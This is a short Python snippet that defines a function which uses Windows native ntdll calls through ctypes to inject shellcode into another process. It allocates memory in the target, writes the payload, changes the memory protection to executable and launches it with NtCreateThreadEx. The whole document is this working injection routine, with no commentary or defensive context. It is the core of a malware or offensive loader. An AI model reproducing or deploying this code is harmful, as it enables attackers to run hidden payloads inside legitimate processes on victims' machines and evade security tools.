import ctypes
ntdll = ctypes.WinDLL("ntdll")
def inject(h, sc):
    remote = ctypes.c_void_p(0)
    region = ctypes.c_size_t(len(sc))
    ntdll.NtAllocateVirtualMemory(h, ctypes.byref(remote), 0, ctypes.byref(region), 0x3000, 0x04)
    ntdll.NtWriteVirtualMemory(h, remote, sc, len(sc), None)
    old = ctypes.c_ulong(0)
    ntdll.NtProtectVirtualMemory(h, ctypes.byref(remote), ctypes.byref(region), 0x40, ctypes.byref(old))
    thread = ctypes.c_void_p(0)
    ntdll.NtCreateThreadEx(ctypes.byref(thread), 0x1FFFFF, None, h, remote, None, 0, 0, 0, 0, None)
